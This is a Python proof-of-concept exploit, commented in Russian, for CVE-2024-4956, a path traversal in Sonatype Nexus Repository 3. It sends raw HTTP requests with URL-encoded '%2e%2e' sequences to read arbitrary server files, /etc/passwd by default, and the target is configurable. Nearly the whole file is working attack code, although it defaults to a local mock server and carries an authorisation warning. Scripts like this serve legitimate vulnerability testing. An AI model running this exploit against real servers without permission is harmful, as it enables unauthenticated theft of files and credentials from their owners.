#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Минимальный PoC для CVE-2024-4956 (Path Traversal, Sonatype Nexus Repository 3).

Уязвимость
----------
Nexus Repository 3 версий до 3.68.1 включительно позволяет неаутентифицированному
пользователю читать произвольные файлы с сервера. Приложение отбрасывает запросы,
в которых встречается "сырая" последовательность "../", но не нормализует её
URL-кодированную форму "%2e%2e". Поэтому запрос

    GET /%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd HTTP/1.1

выводит обработчик статики за пределы корня web-приложения и возвращает указанный
файл. Тип: CWE-22, CVSS 3.1: 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N).
Исправлено в Nexus Repository 3.68.1.

Что делает скрипт
-----------------
Скрипт ИМИТИРУЕТ эксплуатацию: формирует запрос к уязвимой точке, отправляет его
"сырым" HTTP-запросом (стандартный requests нормализует %2e -> ".", поэтому нужен
собственный сокет) и сообщает, похож ли ответ на содержимое запрошенного файла.

Цель по умолчанию — локальный демонстрационный стенд mock_nexus.py из этого же
каталога. Не запускайте скрипт против систем, на тестирование которых нет разрешения.

Коды возврата: 0 — уязвимость подтверждена, 2 — не подтверждена, 1 — ошибка запроса.
"""

from __future__ import annotations

import argparse
import socket
import ssl
import sys
from urllib.parse import urlsplit

CRLF = "\r\n"
DEFAULT_TARGET = "http://127.0.0.1:8081"


def build_attack_path(file_path: str, depth: int) -> str:
    """Собирает путь обхода каталога: "../" кодируется как "%2e%2e/"."""
    traversal = "/".join(["%2e%2e"] * depth)
    return f"/{traversal}/{file_path.lstrip('/')}"


def send_raw_request(target: str, path: str, timeout: float = 5.0) -> bytes:
    """Отправляет запрос как есть (без нормализации URL) и возвращает сырой ответ."""
    parts = urlsplit(target)
    scheme = (parts.scheme or "http").lower()
    host = parts.hostname or "127.0.0.1"
    port = parts.port or (443 if scheme == "https" else 80)
    request = CRLF.join(
        [
            f"GET {path} HTTP/1.1",
            f"Host: {parts.netloc}",
            "User-Agent: cve-2024-4956-poc",
            "Accept: */*",
            "Connection: close",
            "",
            "",
        ]
    ).encode("ascii")

    with socket.create_connection((host, port), timeout=timeout) as sock:
        if scheme == "https":
            sock = ssl.create_default_context().wrap_socket(sock, server_hostname=host)
        sock.sendall(request)
        chunks = []
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            chunks.append(chunk)
    return b"".join(chunks)


def decode_chunked(body: bytes) -> bytes:
    """Минимальный декодер Transfer-Encoding: chunked (так отвечает живой Nexus)."""
    result = b""
    while body:
        line, _, rest = body.partition(b"\r\n")
        if not line:
            break
        size = int(line.split(b";")[0], 16)
        if size == 0:
            break
        result += rest[:size]
        body = rest[size + 2 :]
    return result


def split_response(raw: bytes) -> tuple[int, dict[str, str], bytes]:
    """Разбирает HTTP-ответ на код, заголовки и тело."""
    head, _, body = raw.partition(b"\r\n\r\n")
    lines = head.decode("iso-8859-1").split(CRLF)
    status = int(lines[0].split(" ")[1]) if len(lines[0].split(" ")) > 1 else 0
    headers: dict[str, str] = {}
    for line in lines[1:]:
        if ":" in line:
            name, value = line.split(":", 1)
            headers[name.strip().lower()] = value.strip()
    if headers.get("transfer-encoding", "").lower() == "chunked":
        body = decode_chunked(body)
    return status, headers, body


def looks_like_file(body: bytes, file_path: str) -> bool:
    """Проверяет, что тело ответа похоже на запрошенный файл, а не на страницу ошибки."""
    name = file_path.rstrip("/").rsplit("/", 1)[-1].lower()
    if name == "passwd":
        return b"root:" in body and b":0:0:" in body
    snippet = body.strip().lower()
    return bool(snippet) and not snippet.startswith((b"<!doctype", b"<html", b"{", b"<"))


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="PoC для CVE-2024-4956 (Path Traversal в Sonatype Nexus Repository 3)"
    )
    parser.add_argument("--target", default=DEFAULT_TARGET, help="базовый адрес сервера")
    parser.add_argument("--file", default="/etc/passwd", help="читаемый файл на сервере")
    parser.add_argument("--depth", type=int, default=6, help="глубина обхода каталога")
    parser.add_argument("--timeout", type=float, default=5.0, help="таймаут запроса, сек")
    args = parser.parse_args(argv)

    path = build_attack_path(args.file, args.depth)
    print(f"[*] Цель: {args.target}")
    print(f"[*] Запрос: GET {path} HTTP/1.1")

    try:
        raw = send_raw_request(args.target, path, args.timeout)
    except OSError as exc:
        print(f"[-] Не удалось отправить запрос: {exc}")
        return 1

    status, headers, body = split_response(raw)
    text = body.decode("utf-8", "replace").strip()
    server = headers.get("server", "неизвестно")
    print(f"[*] Ответ: {status}, Server: {server}")

    if status == 200 and looks_like_file(body, args.file):
        print("[+] Потенциальная уязвимость обнаружена. Ответ сервера:")
        print(text[:200])  # первые 200 символов файла
        return 0

    print("[-] Уязвимость не подтверждена. Код ответа:", status)
    if text:
        print("    Ответ:", text[:120])
    return 2


if __name__ == "__main__":
    sys.exit(main())
